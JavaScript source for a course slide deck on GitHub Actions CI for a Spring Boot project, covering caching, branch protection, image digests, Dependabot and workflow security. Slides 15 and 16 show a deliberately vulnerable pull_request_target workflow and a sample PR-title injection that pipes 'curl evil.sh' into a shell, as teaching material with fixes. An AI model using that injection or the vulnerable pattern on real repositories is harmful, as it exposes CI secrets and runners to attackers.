      box('Continuous Integration (CI)', 'A restaurant chain’s food inspector tests every new dish in a <b>clean test kitchen</b> — same scales, same oven, every time. No chef can say <i>“it tasted fine at home.”</i>', 'xanh'),
      box('Branch protection', 'The rule that a dish rejected by the inspector <b>cannot be printed on the menu</b> — however senior the chef. Red pull requests stay locked out of ' + c('main') + '.', 'do2'),
    )}`,
  },

  /* 4. Pipeline overview */
  {
    t: 'LabFlow’s CI pipeline at a glance',
    body: `${svgPipeline()}
    ${box('Why test main again after a PR is already green?', 'Two pull requests can each pass on their own branch and <b>still conflict</b> once merged together. Running ' + c('test') + ' on ' + c('push: [main]') + ' verifies the combined result before ' + c('image') + ' publishes.', 'lam')}`,
  },

  /* 5. ci.yml (1/2) */
  {
    t: 'ci.yml (1/2): triggers, permissions & concurrency',
    body: two(
      cot(
        yml(`# .github/workflows/ci.yml
name: ci
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: ci-\${{ github.ref }}
  cancel-in-progress: true`, { sm: false, hl: [7, 8, 10, 11] }),
        box('File location', 'Committed at ' + c('.github/workflows/ci.yml') + ' — GitHub runs it automatically on every PR and push.', 'lam'),
      ),
      cot(
        box('Triggers: PR + main', 'Every PR is checked before merge; ' + c('push: [main]') + ' verifies the merged state.', 'lam'),
        box('Least privilege: contents: read', 'The automatic ' + c('GITHUB_TOKEN') + ' can only read code by default. Only jobs that truly need more ask for it.', 'xanh'),
        box('Concurrency: cancel-in-progress', 'Pushing 3 commits in a row to a PR cancels the 2 older runs instead of queueing them.', ''),
      ),
      'r46',
    ),
  },

  /* 6. ci.yml (2/2): test job */
  {
    t: 'ci.yml (2/2): the test job',
    body: `${yml(`  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 20
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - uses: actions/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880 # v6.3.0
        with:
          distribution: temurin
          java-version: "21"
          cache: maven
      - run: mvn -B -ntp verify
      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
        if: failure()
        with: { name: surefire-reports, path: target/surefire-reports, retention-days: 7 }`, { sm: true, hl: [5, 6, 10, 11, 13] })}
    ${three(
      box('SHA-pinned actions', 'Tags like ' + c('v7') + ' can move; commit SHAs cannot<br>(' + c('git ls-remote') + ', Nov 2026).', 'lam'),
      box('Maven cache &amp; flags', c('cache: maven') + ' hashes every ' + c('pom.xml') + '. ' + c('-B -ntp') + ' = batch mode, no progress bars.', 'xanh'),
      box('Docker &amp; failure logs', c('ubuntu-24.04') + ' ships Docker for Testcontainers. Reports upload only ' + c('if: failure()') + '.', ''),
    )}`,
  },

  /* 7. image job */
  {
    t: 'The image job: build & push only on main',
    body: `${yml(`image:
  needs: test
  if: github.event_name == 'push' && github.ref == 'refs/heads/main'
  runs-on: ubuntu-24.04
  permissions: { contents: read, packages: write }
  steps:
    - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
    - uses: docker/setup-buildx-action@f87e5991a6d7451dcb8d9637bfbc97413f497069 # v4.4.1
    - uses: docker/login-action@8aa5831fb8d48d8f76594c7ddde61ae58019f550 # v4.8.0
      with: { registry: ghcr.io, username: \${{ github.actor }}, password: \${{ secrets.GITHUB_TOKEN }} }
    - uses: docker/build-push-action@c3c9e263c25d99ce0380d002d59b67737d91b0dc # v7.4.0
      with:
        push: true
        tags: ghcr.io/\${{ github.repository }}/api:\${{ github.sha }}`, { sm: true, hl: [2, 3, 5, 14] })}
    ${three(
      box('Scoped write access', 'Only ' + c('image') + ' gets<br>' + c('packages: write') + ' — and only after ' + c('test') + ' passes on ' + c('main') + '.', 'xanh'),
      box('Commit-SHA tag', 'Every image maps to one commit. Note: ' + c('ghcr.io') + ' requires <b>lowercase</b> repo names.', 'lam'),
      box('Buildx layer cache', 'Add ' + c('cache-from: type=gha') + ' &amp; ' + c('cache-to: type=gha,mode=max') + ' to reuse Docker layers.', ''),
    )}`,
  },

  /* 8. Runner reproduced locally */
  {
    t: 'What a runner actually does — reproduced locally',
    body: `${svgRunner()}
    ${sql(`runner() { docker run --rm --name sb-c17-runner --memory 2g --memory-swap 2g --cpus 2 \\
  $DK -e MAVEN_OPTS=-Xmx768m -v sb-c17-m2:/root/.m2 -v $W:/w -w /w \\
  --entrypoint "" maven:3.9-eclipse-temurin-21 "$@"; }
checkout() { docker run --rm -v $(dirname $W):/p alpine rm -rf /p/ws; rm -rf $W; \\
  git clone -q \${1:-$P} $W && git -C $W log --oneline -1; }`, { lang: 'bash', sm: true })}
    ${box('First-week classic: “Works on my machine, fails in CI”', 'Almost always something only on your laptop: an uncommitted file, a ' + c('.env') + ', a manually started DB, a JAR only in your local ' + c('~/.m2') + ', or your local time zone. A clean clone in a clean container finds all of them first.', 'do2')}`,
  },

  /* 9. Cold vs warm Maven cache */
  {
    t: 'Cold vs warm Maven cache — measured for real',
    body: `${svgCacheBars()}
    ${term(`# Run 1 — fresh runner, empty ~/.m2 (cache miss: 149.0M downloaded)
$ runner mvn -B -ntp verify
tc.postgres:16     Container postgres:16 started in PT3.576290567S
tc.redis:7-alpine  Container redis:7-alpine started in PT1.076718477S
[ERROR] Surefire is going to kill self fork JVM. The exit has elapsed 30 seconds after System.exit(0).
Tests run: 16, Failures: 0, Errors: 0, Skipped: 0   |   BUILD SUCCESS   |   02:03 min   ⏱ 133.5 s

# Run 2 — fresh runner & clone, ~/.m2 restored from cache (cache hit)
$ runner mvn -B -ntp verify
[ERROR] Surefire is going to kill self fork JVM. The exit has elapsed 30 seconds after System.exit(0).
Tests run: 16, Failures: 0, Errors: 0, Skipped: 0   |   BUILD SUCCESS   |   01:06 min   ⏱ 68.8 s`, { sm: true, hl: [5, 6, 10, 11], title: 'reproduced runner · maven:3.9-eclipse-temurin-21' })}`,
  },

  /* 10. The 30 seconds nobody noticed */
  {
    t: 'The 30 seconds nobody noticed: thread dump',
    body: `${term(`$ docker exec sb-c17-runner jcmd <test-jvm-pid> Thread.print   # 8 s after last test finished
"main" #1 [63]   java.lang.Thread.State: WAITING (on object monitor)
  at java.lang.ApplicationShutdownHooks.runHooks(ApplicationShutdownHooks.java:114)
  at java.lang.System.exit(System.java:1921)
  at org.apache.maven.surefire.booter.ForkedBooter.acknowledgedExit(ForkedBooter.java:381)
"SpringApplicationShutdownHook" #24 [219]   java.lang.Thread.State: TIMED_WAITING (parking)
  at com.zaxxer.hikari.pool.HikariPool.getConnection(HikariPool.java:160)
  at jdk.proxy2.$Proxy260.findIncompletePublications(jdk.proxy2/Unknown Source)
  at org.springframework.modulith.events.core.DefaultEventPublicationRegistry.destroy(...:268)
  at org.springframework.boot.SpringApplicationShutdownHook.closeAndWait(...:135)`, { sm: true, hl: [7, 8, 9], title: 'jcmd Thread.print inside sb-c17-runner' })}
    ${svgShutdown()}`,
  },

  /* 11. Fixing the 30-second pause */
  {
    t: 'Fixing the 30-second pause: test-only timeout',
    body: `${java(`@DynamicPropertySource
static void biMat(DynamicPropertyRegistry r) {
    r.add("labflow.jwt.secret", () -> UUID.randomUUID() + "-" + UUID.randomUUID());
    // Postgres stops before Spring closes context; fail fast in 2 s instead of 30 s
    r.add("spring.datasource.hikari.connection-timeout", () -> "2000");
}`, { sm: false, hl: [5] })}
    ${term(`$ runner mvn -B -ntp verify
Tests run: 16, Failures: 0, Errors: 0, Skipped: 0
BUILD SUCCESS
Total time:  41.352 s
⏱ 43.3 s`, { sm: false, hl: [4, 5], title: 'Run 3 — warm cache + 2 s Hikari test timeout' })}
    ${two(
      box('25.5 s saved on every PR', 'Warm run dropped from <b>68.8 s → 43.3 s</b>, and the Surefire kill warning vanished completely.', 'xanh'),
      box('Engineering habit', 'Treat repeating CI warnings as bugs. When time disappears, <b>take a thread dump</b> instead of guessing.', 'lam'),
    )}`,
  },

  /* 12. Red PR stopped */
  {
    t: 'A red PR is stopped: branch protection',
    body: `${term(`$ git switch -c pr-15-ngay && git diff
-        if (start.isAfter(now.plusDays(14))) return Optional.of("TOO_FAR_AHEAD");
+        if (start.isAfter(now.plusDays(15))) return Optional.of("TOO_FAR_AHEAD");
$ runner mvn -B -ntp verify
[ERROR] Tests run: 10, Failures: 1, Errors: 0, Skipped: 0, Time elapsed: 0.084 s <<< FAILURE!
expected: "TOO_FAR_AHEAD"
 but was: null
[ERROR] Failures:
[ERROR]   QuyTacDatTest.khungGio:26
[ERROR] Tests run: 16, Failures: 1, Errors: 0, Skipped: 0
[INFO] BUILD FAILURE
$ echo $?  →  1`, { sm: true, hl: [5, 6, 7, 9, 12], title: 'PR breaks BR-04 (14-day booking window)' })}
    ${svgBranchProt()}`,
  },

  /* 13. Tags move, digests do not */
  {
    t: 'Build & push images: tags move, digests do not',
    body: `${svgTagDigest()}
    ${term(`# Local registry:2 acting as ghcr.io — push commit tag 987c92a and tag latest
987c92a: digest: sha256:6ba353877a24e463c88a040be1b5b5b38c01f9f9bd3daed38613295062b1ad03 size: 856
latest:  digest: sha256:6ba353877a24e463c88a040be1b5b5b38c01f9f9bd3daed38613295062b1ad03 size: 856
# Someone pushes a DIFFERENT image to the same :latest tag
latest:  digest: sha256:cf974c3db139faeb0b0fc486051e7c5b08125cc165b2af5b130a9fcefe65bcb7 size: 856
$ curl -s http://127.0.0.1:41872/v2/labflow-api/tags/list
{"name":"labflow-api","tags":["987c92a","latest"]}
$ docker pull 127.0.0.1:41872/labflow-api@sha256:6ba353877a24e463c88a040be1b5b5b38c01f9f9bd3daed38613295062b1ad03`, { sm: true, hl: [2, 5, 8], title: 'registry:2 · immutable digest vs mutable tag' })}
    <p style="font-size:21px;margin:0">Deploy what CI tested by <b>digest</b> or immutable <b>commit-SHA tag</b>, never <code class="i">:latest</code> — the exact same principle behind SHA-pinning GitHub Actions.</p>`,
  },

  /* 14. Dependabot */
  {
    t: 'Dependabot: automated updates tested by CI',
    body: two(
      cot(
        yml(`# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: maven
    directory: /
    schedule: { interval: weekly }
    groups: # one PR for all Spring bumps
      spring: { patterns: ["org.springframework*"] }
  - package-ecosystem: github-actions
    directory: / # updates SHAs + # vX.Y.Z
    schedule: { interval: weekly }
  - package-ecosystem: docker # Dockerfile base
    directory: /
    schedule: { interval: weekly }`, { sm: true, hl: [7, 8] }),
        box('Tested before merge', 'Every Dependabot PR runs ' + c('ci.yml') + ' — a breaking bump turns red automatically.', 'xanh'),
      ),
      cot(
        term(`$ mvn versions:display-parent-updates ...
The parent project has a newer version:
  spring-boot-starter-parent  4.1.2 -> 4.2.0
Dependencies with newer versions:
  flyway-database-postgresql  12.4.0 -> 13.13.0
  postgresql                  42.7.14 -> 42.7.15
  springdoc-openapi-webmvc-ui 3.1.1 -> 3.2.1
  … (all Spring Boot starters) 4.1.2 -> 4.2.0
Property updates:
  \${spring-modulith.version}  2.1.3 -> 2.2.0`, { sm: true, hl: [3, 5, 10], title: 'mvn versions plugin (LabFlow)' }),
        box('Bump the parent, not lone JARs', 'Flyway &amp; the PostgreSQL driver are managed by Spring Boot’s parent. Never pair Flyway 13 with Boot 4.1 alone — let the ' + c('spring') + ' group move the whole tested set together.', 'do2'),
      ),
    ),
  },

  /* 15. Linting workflows with actionlint */
  {
    t: 'Linting workflows with actionlint',
    body: `${yml(`on: pull_request_target # xau.yml (chao-pr.yml) — DO NOT COPY
jobs:
  chao:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { ref: \${{ github.event.pull_request.head.sha }} }
      - run: echo "Cảm ơn PR \${{ github.event.pull_request.title }}"
      - run: mvn -B verify`, { sm: true, hl: [1, 7, 8, 9] })}
    ${term(`$ actionlint ci.yml xau.yml
xau.yml:10:37: "github.event.pull_request.title" is potentially untrusted.
  avoid using it directly in inline scripts. instead, pass it through an environment variable.
10 |       - run: echo "Cảm ơn PR \${{ github.event.pull_request.title }}"
$ echo $?  →  1   # ci.yml: 0 errors`, { sm: true, hl: [2, 4], title: 'actionlint · static workflow checker' })}
    ${box('What actionlint caught — and what it MISSED', 'Caught: untrusted PR title in shell script. <b>Missed</b>: ' + c('pull_request_target') + ' + checkout fork code (a <b>“pwn request”</b>) leaks secrets — human review must catch it.', 'do2')}`,
  },

  /* 16. Fixing unsafe workflows: Wrong vs Right */
  {
    t: 'Fixing unsafe workflows: Wrong vs Right',
    giua: true,
    body: `${vsd(
      yml(`on: pull_request_target
steps:
  - uses: actions/checkout@v4
    with:
      ref: \${{ github.event.pull_request.head.sha }}
  - run: |
      echo "\${{ github.event.pull_request.title }}"
  - run: mvn -B verify`, { sm: true, hl: [1, 5, 7] }),
      yml(`on: pull_request
steps:
  - uses: actions/checkout@3d3c42e... # v7.0.1
  - env:
      TITLE: \${{ github.event.pull_request.title }}
    run: echo "Cảm ơn PR $TITLE"
  - run: mvn -B -ntp verify`, { sm: true, hl: [1, 4, 5, 6] }),
      '✗ Vulnerable (injection + pwn request)',
      '✓ Safe (env: + plain pull_request)',
    )}
    ${two(
      box('Why inline ${{ … }} is dangerous', 'GitHub pastes ' + c('${{ … }}') + ' <i>before</i> the shell runs. A PR titled<br>' + c('"; curl evil.sh | sh; echo "') + ' executes immediately.', 'do2'),
      box('Need a write token for fork comments?', 'Split into <b>two workflows</b>: ' + c('pull_request') + ' builds untrusted code with no secrets; ' + c('workflow_run') + ' posts the comment without running PR code.', 'xanh'),
    )}`,
  },

  /* 17. Hacker corner */
  {
    t: 'Hacker corner: tj-actions/changed-files (2025)',
    body: `${svgTjActions()}
    ${two(
      box('Why it worked at scale', 'Every workflow referencing<br>' + c('tj-actions/changed-files@v44') + ' trusted a <b>mutable tag</b>. Once the attacker moved tags to a malicious commit, CI runners silently dumped secrets into public logs.', 'do2'),
      box('5 defences — all built into LabFlow’s ci.yml', `<ul style="margin:4px 0 0;font-size:18px;gap:3px">
        <li><b>Pin by full commit SHA</b> — a moved tag changes nothing</li>
        <li><b>Minimal ${c('permissions')}</b> at workflow &amp; job level</li>
        <li>Never run untrusted code with secrets (${c('pull_request_target')})</li>
        <li>Let <b>Dependabot</b> propose weekly SHA updates</li>
        <li><b>Rotate</b> any secret immediately if exposure is suspected</li>
      </ul>`, 'xanh'),
      'r46',
    )}`,
  },

  /* 18. Node.js comparison & CI at work */
  {
    t: 'Spring Boot vs Node.js & CI habits at work',
    body: `${bang(
      ['Aspect', 'Node.js CI', 'Spring Boot CI'],
      [
        ['Setup &amp; cache', c('actions/setup-node') + ' (' + c('cache: npm') + ')', c('actions/setup-java') + ' (' + c('cache: maven') + ')'],
        ['Exact versions', c('npm ci') + ' installs exact lockfile', 'Pinned versions in POM (Boot parent &amp; BOMs)'],
        ['Speed profile', 'Faster installs &amp; lighter test startup', 'Slower (compile, 149 MB JARs, Testcontainers) ⇒ cache &amp; cancel matter more'],
        ['Security rules', 'SHA pins, least privilege, ' + c('env:') + ', no ' + c('pull_request_target'), 'Identical rules — same GitHub Actions threat model'],
      ],
      { crit: true, co: 19 },
    )}
    <p style="font-size:19px;margin:2px 0 0"><b>At work (GitLab CI, Jenkins, GitHub Actions):</b> stages, caches, artifacts &amp; protected branches transfer 1-to-1. Four team rules:</p>
    ${cards([
      ['🚫 No merge on red', 'Never bypass branch protection to ship faster.'],
      ['🧪 Flaky tests', 'Fix or quarantine the same day — never live with them.'],
      ['📜 Read logs first', 'Never click “re-run until green” without reading why it failed.'],
      ['🔧 You broke main', 'Whoever broke ' + c('main') + ' drops everything to fix it first.'],
    ], 4)}`,
  },

  /* 19. Interview questions */
  {
    t: 'What the interviewer will ask',
    body: `${bang(
      ['Interviewer asks', 'Strong, concrete answer'],
      [
        ['“What does your CI pipeline do?”', 'PR: checkout, JDK + Maven cache, ' + c('mvn verify') + ' (Testcontainers), upload reports on failure. ' + c('main') + ': build &amp; push image tagged with commit SHA; branch protection requires ' + c('test') + '.'],
        ['“How do you test against Postgres in CI?”', '<b>Testcontainers</b> starts a real PostgreSQL container on the runner’s Docker; ' + c('@ServiceConnection') + ' wires it into Spring — no shared test DB, no H2 differences.'],
        ['“Why pin actions by commit SHA?”', 'Tags are mutable (<b>tj-actions</b> 2025). A commit SHA is immutable; <b>Dependabot</b> opens weekly PRs to keep pinned SHAs current.'],
        ['“How do you keep secrets safe in CI?”', 'Encrypted CI secrets, least-privilege job permissions, never pass to untrusted code (' + c('pull_request_target') + '), never echo, prefer short-lived <b>OIDC</b> credentials.'],
        ['“CI is slow — what do you do?”', '<b>Measure first.</b> Cache dependencies (POM key), cancel outdated runs, parallelise/split jobs, share Testcontainers across test classes, cache Docker layers (' + c('type=gha') + ').'],
      ],
      { crit: true, co: 18 },
    )}
    ${box('How to stand out in the interview', 'Ground every answer in real numbers and tools you ran: cite <b>133.5 s → 43.3 s</b>, ' + c('jcmd Thread.print') + ', ' + c('actionlint') + ', and <b>tj-actions</b> (2025) instead of generic buzzwords.', 'lam')}`,
  },

  /* 20. Hands-on practice */
  {
    t: 'Hands-on practice (45 minutes)',
    body: `${steps([
      'Add ' + c('ci.yml') + ' to your project. In a clean runner (' + c('maven:3.9-eclipse-temurin-21') + '), run<br>' + c('mvn -B -ntp verify') + ' with an empty volume, then reuse the volume and record both times.',
      'Change one business rule without updating its test, run the runner again, and find which Surefire lines report the expected and actual values.',
      'Fix ' + c('xau.yml') + ': keep the friendly PR greeting while staying completely safe for PRs from forks.',
    ])}
    ${box('Answers', `<ol style="margin:4px 0 0;font-size:19px;gap:5px">
      <li>LabFlow: <b>133.5 s</b> cold → <b>68.8 s</b> cached (<b>43.3 s</b> after the 2 s Hikari timeout fix). Difference is almost entirely downloads.</li>
      <li>${c('[ERROR] Failures:')} names the test; AssertJ prints ${c('expected … but was …')}; full logs live in<br>${c('target/surefire-reports/*.txt')}.</li>
      <li>Use ${c('on: pull_request')} + ${c('env: TITLE: ${{ github.event.pull_request.title }}')} + ${c('echo "Cảm ơn PR $TITLE"')}. Need a write token to comment on forks? Split into ${c('pull_request')} (no secrets) + ${c('workflow_run')} (posts comment only, never runs PR code).</li>
    </ol>`, 'xanh')}`,
  },

  /* 21. Check yourself */
  {
    t: 'Check yourself',
    to: true,
    giua: true,
    body: `<ol>
      <li>Why did LabFlow’s warm CI run take <b>68.8 s</b> instead of <b>43.3 s</b> — and how did we find and fix it?</li>
      <li>How does a Docker image <b>digest</b> (${c('sha256:…')}) differ from a tag (${c(':latest')}) — and how does the same idea apply to GitHub Actions?</li>
      <li>Why did ${c('actionlint')} catch the PR title bug in ${c('xau.yml')} yet miss the ${c('pull_request_target')} vulnerability?</li>
    </ol>
    ${box('Answers', '1) Testcontainers stopped Postgres before Spring Modulith’s shutdown hook ran its destroy query, so Hikari waited its 30 s default timeout; found with ' + c('jcmd Thread.print') + ', fixed via test ' + c('hikari.connection-timeout=2000') + '. 2) A tag can be moved; a digest is an immutable content hash — just like pinning actions by commit SHA. 3) ' + c('actionlint') + ' statically flags untrusted ' + c('${{ … }}') + ' in scripts, but catching ' + c('pull_request_target') + ' + checkout of fork code requires human security review.', 'xanh')}`,
  },

  /* 22. Summary & key terms */
  {
    t: 'Summary & key terms',
    body: `<div style="display:flex;flex-wrap:wrap;gap:8px">
      ${kw('CI', 'build &amp; test on clean VM')}
      ${kw('Runner', 'fresh job machine')}
      ${kw('Cache key', 'hash of pom.xml')}
      ${kw('Image digest', 'immutable sha256')}
      ${kw('SHA pinning', 'immutable action ref')}
      ${kw('Dependabot', 'tested weekly PRs')}
    </div>
    <ul style="font-size:21px">
      <li><b>Pipeline</b>: least-privilege token, SHA-pinned actions, Maven cache, ${c('mvn -B -ntp verify')} (Testcontainers), reports on failure, commit-tagged image on ${c('main')}.</li>
      <li><b>Measured runner</b>: cold <b>133.5 s</b> → cached <b>68.8 s</b> → <b>43.3 s</b> after thread-dumping and fixing the 30 s Hikari/Modulith shutdown pause.</li>
      <li><b>Red PR blocked</b>: rule changed without test ⇒ Maven exits 1 ⇒ branch protection locks merge.</li>
      <li><b>Immutability &amp; security</b>: deploy by digest or commit SHA (never ${c(':latest')}); lint with ${c('actionlint')}, use ${c('env:')}, avoid ${c('pull_request_target')} on fork code (<b>tj-actions</b> 2025).</li>
    </ul>
    ${box('Next &amp; Practice', '<b>Chapter 18 — Team workflow</b> (CODEOWNERS, PR reviews, Modulith event log) · Hands-on track at <b>cuongthai.com/courses/spring-boot</b>', 'lam')}`,
  },
]);
